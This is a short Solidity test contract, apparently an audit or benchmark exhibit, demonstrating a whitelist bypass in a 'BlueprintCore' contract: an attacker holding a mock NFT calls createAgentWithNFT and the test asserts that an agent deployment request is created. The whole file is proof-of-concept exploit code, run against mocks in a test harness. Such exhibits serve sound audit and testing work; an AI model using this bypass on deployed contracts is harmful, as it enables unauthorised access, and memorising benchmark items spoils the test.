// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC4);
        address whitelisted = address(0xBEEF);

        // Admin configures a whitelist period and NFT contract.
        blueprint.addWhitelistAddress(whitelisted);
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 tokenId = 1;
        nft.mint(attacker, tokenId);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        bytes32 freshProjectId = keccak256("fresh-project-for-nft-bypass");
        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithNFT,
            (freshProjectId, "base64Proposal", address(0), "serverURL", tokenId)
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "agent creation did not occur"
        );
    }
}
